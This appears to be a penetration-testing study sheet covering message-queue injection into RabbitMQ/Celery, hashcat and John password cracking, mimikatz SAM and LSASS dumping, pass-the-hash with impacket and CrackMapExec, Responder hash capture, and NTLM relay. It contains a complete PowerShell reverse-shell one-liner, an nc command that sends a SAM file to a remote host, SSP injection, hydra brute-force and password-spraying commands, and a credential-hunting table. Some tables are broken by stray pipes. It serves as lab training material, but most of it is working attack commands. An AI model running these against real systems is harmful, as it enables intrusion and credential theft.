## 12.21 Message Queue Exploitation — RabbitMQ / Celery / Redis

```text
[MQ]
  ├─ Access to Management (15672)
  ├─ discover vhost / queue / consumer
  ├─ Reading worker code (tasks.py) for message format
  ├─ Subscribe on the result channel
  ├─ Publish fake message
  └─ Capture result
```

### 12.21.1 Access to RabbitMQ Management

```bash
# Credentials and access testing
curl -s -u guest:guest http://$IP:15672/api/overview | head -c 300
curl -s -u user:pass http://$IP:15672/api/whoami

# List of vhosts
curl -s -u user:pass http://$IP:15672/api/vhosts | jq -r '.[].name'

# List of queues and status of consumers
curl -s -u user:pass "http://$IP:15672/api/queues/%2F" | jq '.[] | {name, consumers, messages, state}'

# Details of a queue
curl -s -u user:pass "http://$IP:15672/api/queues/%2F/<QUEUE>" | jq '{name, consumers, messages}'

# read the message without deleting (peek)
curl -s -u user:pass -X POST "http://$IP:15672/api/queues/%2F/<QUEUE>/get" \
  -H 'Content-Type: application/json' \
  -d '{"count":10,"ackmode":"ack_requeue_true","encoding":"auto"}'
```

| Let's see | Meaning | After that |
|---|---|---|
| `consumers >= 1` | live worker | It can be triggered |
| `consumers = 0` | dead worker | Find another way or wait |
| `messages > 100000` | crowded queue | Delayed processing |
| `messages < 1000` | empty queue | The trigger responds quickly |
| `state: running` | active | ready to inject |

### 12.21.2 Discover the message format (Celery)

```bash
# Find the worker code (in the Git repository or on disk)
cat /app/tasks.py
grep -rn "@shared_task\|@app.task" /app /opt 2>/dev/null
```

```python
# Task definition example
@shared_task
def send_environment_variables_to_chat(sender_id: int, chat_id: int):
    ...
```

```json
{
  "properties": {
    "content_type": "application/json",
    "content_encoding": "utf-8",
    "delivery_mode": 2,
    "headers": {
      "task": "app.tasks.<TASK_NAME>",
      "id": "<UUID>"
    }
  },
  "routing_key": "<QUEUE_NAME>",
  "payload": "[[<ARG1>, <ARG2>], {}, {\"callbacks\": null, \"errbacks\": null, \"chain\": null, \"chord\": null}]",
  "payload_encoding": "string"
}
```

| Field | From where |
|---|---|
| `task` | Full function name of `tasks.py` |
| `routing_key` | The name of the queue from the previous step |
| `payload` | function arguments respectively |
| `headers.id` | A random UUID |

```bash
# Send message to default exchange
curl -s -u user:pass -H "Content-Type: application/json" -X POST \
  --data @payload.json \
  "http://$IP:15672/api/exchanges/%2F/amq.default/publish"
# ↳ {"routed":true} means delivered
```

### 12.21.3 Subscribe on Redis Pub/Sub before Trigger

Messages are not stored in the channel; Subscribe **before** the trigger.

```python
# /tmp/listen.py — Subscribe to the RESP protocol
import socket, sys
s = socket.socket(); s.settimeout(120.0)
s.connect(("<REDIS_IP>", 6379))
chan = b"<CHANNEL>"
req = b"*2\r\n$9\r\nSUBSCRIBE\r\n$%d\r\n%s\r\n" % (len(chan), chan)
s.sendall(req)
while True:
    data = s.recv(65536)
    if not data: break
    sys.stdout.write(data.decode("utf-8", errors="ignore")); sys.stdout.flush()
```

```bash
# Running the listener in the background, then the trigger
python3 /tmp/listen.py > /tmp/out.txt 2>&1 &
sleep 1
# ... send payload ...
sleep 3 && cat /tmp/out.txt
```

| RESP section | Meaning |
|---|---|
| `*2\r\n` | Array with 2 members |
| `$9\r\nSUBSCRIBE\r\n` | 9 character string |
| `$<LEN>\r\n<CHANNEL>` | Channel name with exact length |

```bash
# Alternative: with redis-cli
redis-cli -h $IP -a "$PASS" SUBSCRIBE <CHANNEL>
redis-cli -h $IP --user default --pass "$PASS" PSUBSCRIBE '*'
```

### 12.21.4 Alternative routes

| Problem | The solution |
|---|---|
| `consumers = 0` | wait A worker may run periodically |
| Celery format rejected | Test version 4 and 5 together |
| Redis has a password | Read the password from `.env` or `redis.conf` |
| UI is closed | Direct AMQP on 5672 with `pika` |
| unknown queue | `rabbitmqctl list_queues` or API `/api/queues` |

```python
# Send directly with pika (when UI is closed)
import pika, json
creds = pika.PlainCredentials('user', 'pass')
conn = pika.BlockingConnection(pika.ConnectionParameters('<IP>', 5672, '/', creds))
ch = conn.channel()
ch.basic_publish(exchange='', routing_key='<QUEUE>', body=json.dumps(task_payload))
```

**Rule:** `available queue` does not mean `live worker`. Check `consumers` before creating time-consuming payload.


# 13. Password Attacks and Cracking

## 13.1 Password Cracking


### 13.1.1 Symmetric Encryption
**Advanced Encryption Standard (AES)**

#### 13.1.1.1 Asymmetric Encryption
**RSA**
- Public Key (to encrypt)
- Private Key (for decrypt)

### 13.1.2 Hash
One-way

| Tools   | Feature           |
| ------- | --------------- |
| Hashcat | GPU → very fast |
| John    | CPU → Simple      |

```bash
echo -n "secret" | sha256sum
```

| Section   | Order   | Explanation                              |
| ----- | ------- | ---------------------------------- |
| 3     | `wc -c` | Count the number of bytes/characters in the input  |
### 13.1.3 hashcat
```bash
cd /d D:\hashcat-7.1.2\hashcat-7.1.2

# See device
hashcat.exe -I

# Speed test
hashcat.exe -b

# Run with GPU
hashcat.exe -D 2 ...
```


#### 13.1.3.1 Rule-Based Attack

```bash
echo -e ':\n\$1\n\$!' > myrules.rule
```
The `-e` switch tells Linux to interpret "control characters" (like `\n`, which is a newline).
```
:
$1
$!
```

```bash
sed -i '/^1/d' demo.txt
```

| Section        | Meaning          | Explanation                                  |
| ---------- | ------------- | -------------------------------------- |
| `sed`      | Stream Editor | Text editing tool in the command line           |
| `-i`       | in-place      | Direct change on the file (no separate output) |
| `'/^1/d'`  | Template + command  | Lines starting with `1` are deleted   |
| `^`        | beginning of the line     | That is, only if `1` is the first line           |
| `d`        | delete        | Delete line                                 |
| `demo.txt` | Input file    | The file in which the operation method is performed         |
```bash
echo \$1 > demo.rule
```
| Section         | Meaning            | Explanation                                  |
| ----------- | --------------- | -------------------------------------- |
| `echo`      | Print text         | Sends the text to the output               |
| `\$1`       | rule in Hashcat | Add the character `1` to the end of the password |
| `\`         | escape          | Prevent interpretation of `$1` by the shell          |
| `>`         | redirect        | Writes the output in the file            |
| `demo.rule` | file rule       | Rules file for Hashcat               |
##### 13.1.3.1.1 Rules

| Roll  | Explanation                         | Input example | Output    |
| ---- | ----------------------------- | ---------- | -------- |
| `c`  | The first letter is capitalized, the rest are small       | password   | Password |
| `u`  | All capital letters                 | password   | PASSWORD |
| `l`  | All lowercase letters                 | PASSWORD   | password |
| `t`  | Reverse case (lowercase ↔ uppercase) | PassWord   | pASSwORD |
| `$X` | Add character to the end     | pass       | pass1    |
| `^X` | Add character to first     | pass       | 1pass    |
| `r`  | Reverse the entire string            | pass       | ssap     |
| `d`  | Double the password           | pass       | passpass |
| `f`  | mirror (original + opposite)          | pass       | passssap |
| `}`  | rotate right                   | pass       | spas     |
| `{`  | rotate left                     | pass       | assp     |
| :    | Nothing / Colon               | password   | password |
**number rules:**

|  Roll   | Explanation                  | Example | Output   |
| ------ | ---------------------- | ---- | ------- |
| `$1`   | Add 1           | pass | pass1   |
| `$123` | Add some characters | pass | pass123 |
| `^1`   | Add 1 first       | pass | 1pass   |
**Special Character:**

| Roll  | Explanation        | Example | Output |
| ---- | ------------ | ---- | ----- |
| `$!` | Add! | pass | pass! |
| `$@` | add @ | pass | pass@ |
| `$#` | add # | pass | pass# |
**Replace:**

| Roll   | Explanation | Example     | Output    |
| ----- | ----- | -------- | -------- |
| `sa@` | a → @ | password | p@ssword |
| `so0` | o → 0 | password | passw0rd |
| `se3` | e → 3 | hello    | h3llo    |
| `si1` | i → 1 | admin    | adm1n    |

| Roll   | Explanation               | Example     | Output   |
| ----- | ------------------- | -------- | ------- |
| `[`   | Delete the first character   | password | assword |
| `]`   | Remove the last character   | password | passwor |
| `D0`  | Delete the index 0 character | pass     | ass     |
| `xNM` | substring           | password | pass    |
**Insert / Overwrite:**

| Roll   | Explanation                | Example | Output |
| ----- | -------------------- | ---- | ----- |
| `iNX` | Insertion in N position      | pass | paXss |
| `oNX` | substitution at the N position | pass | paXs  |
**Combine Rules:**

| Roll          | Explanation              | Output       |
| ------------ | ------------------ | ----------- |
| `c $1`       | Big first + last number | Password1   |
| `c $1 $!`    | big + number + !     | Password1!  |
| `sa@ $1`     | leet + number         | p@ssword1   |
| `c sa@ $123` | professional            | P@ssword123 |

**example:**
```bash
c $1 $3 $7 $!
c $1 $3 $7 $@
c $1 $3 $7 $#
```

|Section|Work|
|---|---|
|c|Capital first letter|
|$1 $3 $7|Add 137|
|$!|Add!|
##### 13.1.3.1.2 Rule table

| No | Target type                      | Appropriate rule                          | Explanation                                                          | Power                                      | Speed                                          | Practical example                                                     | Strategy                              | Professional tips                                                           |
| ----- | ---------------------------- | ----------------------------------- | -------------------------------------------------------------- | ----------------------------------------- | --------------------------------------------- | ------------------------------------------------------------- | ------------------------------------- | ---------------------------------------------------------------------- |
| 1     | Normal user                   | best66.rule                         | Simple patterns like adding numbers, capital letters, symbols               | average                                     | quick                                          | `password -> Password1`                                       | Start with a large wordlist and rule style      | Suitable for quick testing and avoiding slowdowns                               |
| 2     | organization / company                | best64.rule + custom                | Follow the policy: at least one capital letter, number and symbol               | up                                      | average                                         | `Password -> Password123!`                                    | Phased: first light, then heavy        | The combination of standard and custom rules increases the probability of success         |
| 3     | Targeted attack    | custom rule                         | Precise changes based on user recognition and personal patterns                | very high                                 | medium to slow                                  | `ali -> Ali123!`                                              | First, accurate guesses with custom wordlist | This method requires collecting personal information and user habits               |
| 4     | Big wordlist                | best66.rule                         | If the wordlist is big, we use light rule                   | average                                     | quick                                          | `rockyou.txt + best66.rule`                                   | Step by step: quick test                    | Heavy rule on large wordlist = too slow and often unnecessary              |
| 5     | Small wordlist                | dive.rule                           | For a small wordlist, you can use heavy rule                       | very high                                 | slow                                           | `custom.txt + dive.rule`                                      | Accurate test on a small number of passwords           | Suitable for special purpose or little information                                       |
| 6     | Balance of speed and power            | best66.rule / dive.rule / none      | The choice is based on the trade-off between speed and power                       | best66: medium, dive: very strong, none: weak | best66: fast, dive: very slow, none: very fast | Example: `rockyou + best66`, `custom + dive`                     | Start light, then heavy                | There is no magic rule; Human and target behavior should be analyzed     |
| 7     | Step-by-step attack (pro strategy) | best66.rule → bigger rules → custom | First, we test quickly, then if it doesn't work, heavy and custom rules      | Stepwise increase                           | Stepwise increase                               | Step 1: rockyou+best66, step 2: rockyou+dive, step 3: custom | Start with light, then heavy, then custom    | the method of professionals; Always step by step and smart                             |
| 8     | Golden tip                   | custom wordlist + custom rules      | No magic rule is ready; Rule should imitate human behavior | very high                                 | medium to slow                                  | For Japanese student: `sakura123, anime2024`                  | Knowing the user = designing rules and wordlist  | The intelligent combination of rule and target wordlist increases the chance of success |

Note:
	best66.rule

	rockyou-30000.rule

```bash
hashcat -r demo.rule --stdout demo.txt
```

| Section            | Meaning      | Explanation                                    |
| -------------- | --------- | ---------------------------------------- |
| `hashcat`      | crack tool | To test and crack the password                     |
| `-r demo.rule` | rule file | Using the built-in rule                |
| `--stdout`     | Output only | No crack, just shows the result of the changes |
| `demo.txt`     | wordlist  | List of passwords                             |

```bash
hashcat -m 0 crackme.txt rockyou.txt -r demo3.rule --force
```

	/usr/share/hashcat/rules/

### 13.1.4 Cracking Methodology

```bash
hashid f621b6c9eab51a3e2f4e167fee4c6860
```

```bash
hash-identifier f621b6c9eab51a3e2f4e167fee4c6860
```

### 13.1.5 Password Manager

```powershell
Get-ChildItem -Path C:\ -Include *.kdbx -File -Recurse -ErrorAction SilentlyContinue
```

turn to hash:
```bash
keepass2john Database.kdbx > keepass.hash
```

	Database:$keepass$*2*60*0*...   =>   delete "Database:"

finding hash mode:
```bash
hashcat --help | grep -i KeePass
```

attack:
```bash
hashcat -m 13400 keepass.hash /usr/share/wordlists/rockyou.txt -r /usr/share/hashcat/rules/rockyou-30000.rule --force
```

#### 13.1.5.1 Credential

| Purpose                    | System   | Order                                                                    | What does he find?       | Important point                 |
| ---------------------- | ------- | ------------------------------------------------------------------------ | -------------------- | ------------------------ |
| 📦 Password Manager    | Linux   | `find / -name "*.kdbx" 2>/dev/null`                                      | KeePass files     | very valuable             |
| 📦 Password Manager    | Windows | `Get-ChildItem -Path C:\ -Include *.kdbx -Recurse`                       | KeePass database      | First Documents            |
| 🔑 SSH Keys            | Linux   | `find / -name "id_rsa" 2>/dev/null`                                      | SSH key             | No password = direct login |
| 🔑 SSH Keys            | Linux   | `ls -la ~/.ssh/`                                                         | Current user keys    | The fastest check             |
| 🔑 SSH Keys            | Windows | `Get-ChildItem -Path C:\Users\ -Include id_rsa -Recurse`                 | SSH key             | Some devs have          |
| 🌐 Browser Data        | Windows | `dir C:\Users\*\AppData\Local\Google\Chrome\`                            | Chrome data          | Password and cookie             |
| 🌐 Browser Data        | Windows | `dir C:\Users\*\AppData\Roaming\Mozilla\`                                | Firefox profile      | login + key              |
| 📝 Text files       | Linux   | `find / -name "*.txt" 2>/dev/null`                                       | Notes           | The password has been leaked            |
| 📝 Text files       | Windows | `Get-ChildItem -Path C:\Users\ -Include *.txt -Recurse`                  | txt files         | There are many devs          |
| 🔍 Password search     | Linux   | `grep -Ri "password" /home 2>/dev/null`                                  | Password inside the file      | very important                 |
| 🔍 Password search     | Windows | `Select-String -Path "C:\Users\*" -Pattern "password" -Recurse`          | credential inside the file | strong                      |
| 🔐 Config Files        | Linux   | `find / -name "*.conf" 2>/dev/null`                                      | configs             | db password              |
| 🔐 Config Files        | Windows | `Get-ChildItem -Include *.config,*.xml -Recurse`                         | config app           | connection string        |
| 📥 Downloads           | Linux   | `ls -la /home/*/Downloads`                                               | Download file         | sometimes credential          |
| 📥 Downloads           | Windows | `dir C:\Users\*\Downloads`                                               | files              | Check quickly               |
| 🖥 Desktop             | Linux   | `ls -la /home/*/Desktop`                                                 | Important files         | Shortcuts               |
| 🖥 Desktop             | Windows | `dir C:\Users\*\Desktop`                                                 | files              | very important                 |
| ⚡ Quick search          | Linux   | `find / -type f \( -name "*.kdbx" -o -name "id_rsa" -o -name "*.txt" \)` | all together             | Time saving           |
| ⚡ Quick search          | Windows | `Get-ChildItem -Recurse -Include *.kdbx,id_rsa,*.txt`                    | all together             | quick                     |
| 🧠 Credential keywords | Linux   | `grep -Ri "pass\|secret\|token" /`                                       | token/secret         | more advanced               |
| 🧠 Credential keywords | Windows | `Select-String -Pattern "pass,secret,key"`                               | credential           | You have to use a lot    |

### 13.1.6 SSH Private Key Passphrase

id_rsa
```bash
chmod 600 id_rsa
```

turn to hash:
```bash
ssh2john id_rsa > ssh.hash
```

	id_rsa:$sshng$6$...   =>  delete "id_rsa:"

finding hash mode:
```bash
hashcat -h | grep -i ssh
```

**Exception: (HASHCAT)**
```bash
hashcat -m 22921 ssh.hash ssh.passwords -r ssh.rule --force
```
	Token length exception

**Sloution: (JohnTheRipper)**
```bash
cp /etc/john/john.conf myfull.conf
```

```bash
sudo sh -c 'cat ssh.rule >> myfull.conf'
```

| Section    | Meaning                 |
| ------ | -------------------- |
| `sh`   | Run the shell          |
| `-c`   | Execute command string |
```bash
john --wordlist=ssh.passwords --rules=sshRules --config=myfull.conf ssh.hash
```
	john --wordlist=wordlist.txt --rules=SSH --config=myfull.conf hash.txt
	 --rukes=    =>   [List.Rules:???]



### 13.1.7 Cracking NTLM

	C:\Windows\System32\config\SAM

```powershell
Get-LocalUser
```
#### 13.1.7.1 mimikatz
```powershell
cd C:\tools
.\mimikatz.exe
```

**activate debug:**
```powershell
privilege::debug
```
	activate SeDebugPrivilege
**catch SYSTEM:**
```powershell
token::elevate
```
	need SeDebugPrivilege
**extraction hash from SAM:**
```powershell
lsadump::sam
```
	User : corp
	Hash NTLM: 2892d26cdf84d7a70e2eb3b9f05c425e

	User : nelly
	Hash NTLM: 3ae8e5f0ffabb3a627672e1600f1ba10

```powershell
sekurlsa::logonpasswords
```

finding mode:
```bash
hashcat --help | grep -i ntlm
```

**attck:**
```bash
hashcat -m 1000 nelly.hash /usr/share/wordlists/rockyou.txt -r /usr/share/hashcat/rules/best66.rule --force
```

```bash
# Extract all hashes
impacket-secretsdump -sam sam -system system LOCAL

# Save to file
impacket-secretsdump -sam sam -system system LOCAL > hashes.txt

# With SECURITY hive (for cached credentials)
impacket-secretsdump -sam sam -system system -security security LOCAL
```
### 13.1.8 Passing NTLM

| Condition                          | Explanation                                                                            | The result if not established                                        |
| ---------------------------- | -------------------------------------------------------------------------------- | ------------------------------------------------------------- |
| The existence of a user + the same password | The same username and password (as a result, the same NTLM hash) must exist on the target system | Login fails                               |
|  Admin access                | The account must be an Administrators member on the target system                                 | You cannot get shell or code execution                       |
| UAC                          | UAC remote restrictions are enabled (new Windows)                                | Remote command execution is blocked (unless with real Administrator) |
Cracking NTLM

#### 13.1.8.1 PtH tools
| Tools            | Application               | Code                 |
| ---------------- | -------------------- | -------------------- |
| smbclient        | SMB access        | SMB             |
| CrackMapExec     | enumeration          | CrackMapExec    |
| impacket-psexec  | get shell (SYSTEM) | impacket-psexec |
| impacket-wmiexec | get shell (user)   | impacket-psexec |
| Mimikatz         | Internal PtH            | mimikatz        |
##### 13.1.8.1.1 SMB
```bash
smbclient \\\\10.10.10.10\\secrets -U Administrator --pw-nt-hash 7a38310ea6f0027ee955abed1762964b
```
SMB

.\nc.exe 10.10.10.10 4445 < C:\Users\enterpriseuser\sam -q 0
##### 13.1.8.1.2 impacket-psexec
```bash
impacket-psexec -hashes 00000000000000000000000000000000:7a38310ea6f0027ee955abed1762964b Administrator@10.10.10.10
```
LM hash is not used at all in new systems (almost always disabled)

| Section    | Explanation           |                                  |
| ------ | --------------- | -------------------------------- |
| LMHash | old (weak) hash | 00000000000000000000000000000000 |
| NTHash | The actual NTLM hash   | 7a38310ea6f0027ee955abed1762964b |
##### 13.1.8.1.3 impacket-wmiexec
```bash
impacket-wmiexec -hashes 00000000000000000000000000000000:hash Administrator@IP
```

##### 13.1.8.1.4 CrackMapExec
```bash
crackmapexec smb 10.10.10.10/24 -u Administrator -H 7a38310ea6f0027ee955abed1762964b
```

```bash
crackmapexec smb 10.10.10.10 -u admin -H hash -x "whoami"
```

###### 13.1.8.1.4.1 CrackMapExec full

| Protocol           | Complete sample order                                                                        | Explanation                         |
| ---------------- | --------------------------------------------------------------------------------------- | ----------------------------- |
| smb              | `crackmapexec smb 10.10.10.10/24 -u Administrator -H <hash>`                            | Login test with NTLM on the whole network |
| smb (command)    | `crackmapexec smb 10.10.10.10 -u admin -H <hash> -x "whoami"`                          | Command execution                   |
| smb (dump creds) | `crackmapexec smb 10.10.10.10 -u admin -H <hash> --sam`                                | Dump the SAM                 |
| smb (shares)     | `crackmapexec smb 10.10.10.10 -u admin -H <hash> --shares`                             | View shares                  |
| winrm            | `crackmapexec winrm 10.10.10.10 -u admin -H <hash>`                                    | WinRM login test               |
| winrm (command)  | `crackmapexec winrm 10.10.10.10 -u admin -H <hash> -x "whoami"`                        | Run PowerShell              |
| rdp              | `crackmapexec rdp 10.10.10.10 -u admin -H <hash>`                                      | RDP login test                 |
| ssh              | `crackmapexec ssh 10.10.10.10 -u root -p password`                                     | SSH test with password              |
| ssh (command)    | `crackmapexec ssh 10.10.10.10 -u root -p password -x "id"`                             | Command execution                   |
| mssql            | `crackmapexec mssql 10.10.10.10 -u sa -p password`                                     | Connect to SQL Server           |
| mssql (query)    | `crackmapexec mssql 10.10.10.10 -u sa -p password -q "SELECT name FROM sys.databases"` | Query execution                   |
| ldap             | `crackmapexec ldap 10.10.10.10 -u user -p password`                                    | active directory enumeration    |
| ldap (users)     | `crackmapexec ldap 10.10.10.10 -u user -p password --users`                            | List of users                   |
| ftp              | `crackmapexec ftp 10.10.10.10 -u user -p password`                                     | FTP test                       |
| wmi              | `crackmapexec wmi 10.10.10.10 -u admin -H <hash> -x "whoami"`                          | Run the command with WMI            |
| vnc              | `crackmapexec vnc 10.10.10.10 -p password`                                             | VNC test                       |
### 13.1.9 Cracking Net-NTLMv2

**bind shell**
```bash
nc 10.10.10.10 4444
```
	PORT    STATE SERVICE
	445/tcp open  microsoft-ds

	139/tcp open  netbios-ssn

	smb2-security-mode:
    Message signing enabled but not required

```powershell
net user paul
```
	Local Group Memberships      *Remote Desktop Users *Users
**Local**
```powershell
ip a
# tap0 → 10.10.10.10
```

```bash
sudo responder -I tap0
```
**bind shell**
```powershell
dir \\10.10.10.10\test
```
	in responder:  paul::FILES01:1f9d4c51f6e74653:795F138EC69C274D0FD53BB32908A72B:010100000000...

**crack hash**
```bash
hashcat -hh | grep -i "ntlm"
# 5600 → NetNTLMv2
```
	5500 | NetNTLMv1
	5600 | NetNTLMv2
	1000 | NTLM

```bash
hashcat -m 5600 paul.hash /usr/share/wordlists/rockyou.txt --force
```

#### 13.1.9.1 RDP
| Method                          | Tools                    | Authentication type           | Order / method                                              |
| ---------------------------- | ------------------------ | ------------------------ | -------------------------------------------------------- |
| Normal RDP (Windows)          | `mstsc`                  | Username + Password      | `mstsc` → Enter IP and user                            |
| RDP from Linux                | `xfreerdp`               | Username + Password      | `xfreerdp /u:user /p:pass /v:IP`                         |
| RDP with domain                 | `xfreerdp`               | Domain + User + Password | `xfreerdp /u:domain\\user /p:pass /v:IP`                 |
| RDP with hash (PtH)            | `xfreerdp`               | NTLM Hash                | `xfreerdp /u:user /pth:HASH /v:IP`                       |
| RDP with credential file       | `rdesktop`               | Username + Password      | `rdesktop -u user -p pass IP`                            |
| RDP with pass-the-hash (old) | `rdesktop`               | Hash (Limited)             | Usually poor support                                      |
| RDP with Kerberos ticket       | `xfreerdp`               | Ticket                   | `xfreerdp /u:user /d:domain /kdc:IP /v:IP`               |
| RDP with certificate           | `xfreerdp`               | Cert auth                | `xfreerdp /cert:ignore /u:user /p:pass /v:IP`            |
| RDP with NLA disabled           | `xfreerdp`               | simpler                  | `xfreerdp /sec:rdp /u:user /p:pass /v:IP`                |
| RDP with TLS forcing           | `xfreerdp`               | TLS                      | `xfreerdp /sec:tls /u:user /p:pass /v:IP`                |
| RDP with proxy                 | `proxychains + xfreerdp` | Username + Password      | `proxychains xfreerdp /u:user /p:pass /v:IP`             |
| RDP via SSH Tunnel       | `ssh + xfreerdp`         | Username + Password      | `ssh -L 3389:target:3389 user@jump` + connect to localhost |
| RDP Relay Attack             | `ntlmrelayx`             | No password               | `ntlmrelayx.py -t rdp://IP`                              |
| RDP with CrackMapExec          | `crackmapexec`           | Password / Hash          | `crackmapexec rdp IP -u user -p pass`                    |
| RDP Brute-force              | `hydra`                  | Password list            | `hydra -l user -P passlist rdp://IP`                     |
| RDP with Evil-WinRM (alternative)  | `evil-winrm`             | Password / Hash          | `evil-winrm -i IP -u user -p pass`                       |
| RDP GUI in Kali              | Remmina                  | Username + Password      | GUI (no CLI)                                           |

### 13.1.10 Relaying Net-NTLMv2
**ntlmrelayx**
```bash
impacket-ntlmrelayx --no-http-server -smb2support -t 10.10.10.10 -c "powershell -enc BASE64_REVSHELL"
```
**BASE64_REVSHELL**
```powershell
# Nikhil SamratAshok Mittal: http://www.labofapenetrationtester.com/2015/05/week-of-powershell-shells-day-1.html

$client = New-Object System.Net.Sockets.TCPClient('10.10.10.10',80);$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex ". { $data } 2>&1" | Out-String ); $sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()
```
	TCPClient('10.10.10.10',8080)  => change!

```bash
echo -n '$client = New-Object System.Net.Sockets.TCPClient("10.10.10.10",4444);$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes,0,$bytes.Length)) -ne 0){$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0,$i);$sendback = (iex ". { $data } 2>&1" | Out-String ); $sendback2 = $sendback + "PS " + (pwd).Path + "> ";$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()' | iconv -t UTF-16LE | base64 -w 0
```

| Section                | Meaning          |
| ------------------ | ------------- |
| `--no-http-server` | SMB only       |
| `-smb2support`     | SMB2 support |
| `-t`               | Target (FILES02) |
| `-c`               | execution order    |
**Listener**
```bash
nc -nvlp 8080
```
**bind shell**
```bash
nc 10.10.10.10 4444
```

```powershell
dir \\10.10.10.10\test
```

**Note:**
	⚠️ UAC Remote Restrictions
	if:
Administrator ≠ user
UAC is active

❌ command execution fails



#### 13.1.10.1 Normal mode
```bash
xfreerdp /u:"CORP\\Administrator" /p:"QWERTY123\!@#" /v:10.10.10.10 /dynamic-resolution
```
	whoami or echo %USERDOMAIN% or systeminfo or Get-ComputerInfo
	nmap or nslookup: LDAP (389) or Kerberos (88)
	enum4linux IP
```powershell
cd C:\tools\mimikatz\
```

```powershell
.\mimikatz.exe
```

```powershell
privilege::debug
```

```powersehll
sekurlsa::logonpasswords
```

```bash
impacket-wmiexec -debug -hashes 00000000000000000000000000000000:160c0b16dd0ee77e7c494e38252f7ddf CORP/Administrator@10.10.10.10
```
---
#### 13.1.10.2 Credential Guard mode
```bash
xfreerdp /u:"CORP\\Administrator" /p:"QWERTY123\!@#" /v:10.10.10.10 /dynamic-resolution
```
**confirm the Credential Guard:**
```powershell
Get-ComputerInfo
```

```powershell
cd C:\tools\mimikatz\
```

```powershell
.\mimikatz.exe
```

```poweshell
privilege::debug
```

```powershell
sekurlsa::logonpasswords
```
**Injecting SSP:**
```powershell
privilege::debug
```

```powershell
misc::memssp
```

```bash
xfreerdp /u:"CORP\\Administrator" /p:"QWERTY123\!@#" /v:10.10.10.10 /dynamic-resolution
```

```powerhell
type C:\Windows\System32\mimilsa.log
```



## 13.2 Password Attacks


### 13.2.1 SSH

**Scenario:** Dictionary attack on SSH service on non-standard port 2222 to find user password.

| Command                                                                            | Machine/server | Description                                                                                                 |
| ---------------------------------------------------------------------------------- | ---------- | ------------------------------------------------------------------------------------------------------- |
| `sudo nmap -sV -p 2222 10.10.10.10`                                             | Kali       | Scan port 2222 to verify the existence of the SSH service and detect its version                                                |
| `cd /usr/share/wordlists/`                                                         | Kali       | Change the path to the wordlists directory                                                                       |
| `ls`                                                                               | Kali       | List the files in the wordlists directory                                                         |
| `sudo gzip -d rockyou.txt.gz`                                                      | Kali       | extract rockyou.txt.gz zip file for use in dictionary attack                                          |
| `hydra -l user -P /usr/share/wordlists/rockyou.txt -s 2222 ssh://10.10.10.10` | Kali       | Running a dictionary attack with Hydra against SSH for user using wordlist rockyou.txt on port 2222 |

**Result:** Password `$PASS` for user user was found.

---

#### 13.2.1.1 RDP (continued)

**Scenario:** Password Spraying attack with a specific password (SuperS3cure1337#) against a list of usernames to find valid users in the RDP service.

| Command                                                                                          | Machine/server                                              | Description                                                                                               |                                                             |
| ------------------------------------------------------------------------------------------------ | ------------------------------------------------------- | ----------------------------------------------------------------------------------------------------- | ----------------------------------------------------------- |
| `echo -e "daniel\njustin"                                                                        | sudo tee -a /usr/share/wordlists/dirb/others/names.txt` | Kali                                                                                                  | Add the usernames daniel and justin to the names.txt file |
| `hydra -L /usr/share/wordlists/dirb/others/names.txt -p "SuperS3cure1337#" rdp://10.10.10.10` | Kali                                                    | Performing a password spraying attack with a fixed password SuperS3cure1337# against the list of usernames on the RDP service |                                                             |

**Result:** Two users daniel and justin were identified with the password SuperS3cure1337#.

---

#### 13.2.1.2 HTTP POST Login Form

**Scenario:** Dictionary attack on HTTP POST login form in TinyFileManager application using Burp Suite to identify request structure.

| Command                                                                                                                                        | Machine/server | Description                                                                                               |
| ---------------------------------------------------------------------------------------------------------------------------------------------- | ---------- | ----------------------------------------------------------------------------------------------------- |
| `hydra -l user -P /usr/share/wordlists/rockyou.txt 10.10.10.10 http-post-form "/index.php:fm_usr=user&fm_pwd=^PASS^:Login failed. Invalid"` | Kali       | Execute a dictionary attack on the HTTP POST login form by specifying the URL, POST parameters, and the login error identification string |

**Note:** Before this command, a failed login request was intercepted with Burp Suite to identify the POST data structure and the failed login error message.

**Result:** Password `121212` for user user was found.

---



#### 13.2.1.3 Introduction to Encryption, Hashes and Cracking

**Scenario:** Introducing the concepts of cryptography, hashes and password cracking, including calculation of cracking time and comparison of CPU and GPU performance.

| Command                                                                   | Machine/server     | Description                                                         |                                                              |
| ------------------------------------------------------------------------- | -------------- | --------------------------------------------------------------- | ------------------------------------------------------------ |
| `echo -n "secret"                                                         | sha256sum`     | Kali                                                            | Calculate the SHA-256 hash for the string "secret" without the newline character    |
| `echo -n "secret"                                                         | sha256sum`     | Kali                                                            | Repeat the same command to show the consistency of the hash output                |
| `echo -n "secret1"                                                        | sha256sum`     | Kali                                                            | Calculate the SHA-256 hash for the string "secret1" to compare with the previous hash |
| `echo -n "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789" | wc -c`         | Kali                                                            | Counting the number of characters in the character set (62 characters)         |
| `python3 -c "print(62**5)"`                                               | Kali           | Keyspace calculation for a 5-character password with 62 possible characters     |                                                              |
| `hashcat -b`                                                              | Kali           | Running benchmark mode in Hashcat to measure hash speed on CPU |                                                              |
| `hashcat.exe -b`                                                          | Windows with GPU | Running benchmark mode in Hashcat to measure hash speed on GPU |                                                              |
| `python3 -c "print(916132832 / 134200000)"`                               | Kali           | Calculation of the time to crack a 5-character password with SHA-256 on the CPU               |                                                              |
| `python3 -c "print(916132832 / 9276300000)"`                              | Kali           | Calculating the time to crack a 5-character password with SHA-256 on GPU               |                                                              |
| `python3 -c "print(62**8)"`                                               | Kali           | Calculate keyspace for 8 character password                        |                                                              |
| `python3 -c "print(218340105584896 / 9276300000)"`                        | Kali           | Calculating the time to crack an 8-character password with SHA-256 on GPU               |                                                              |
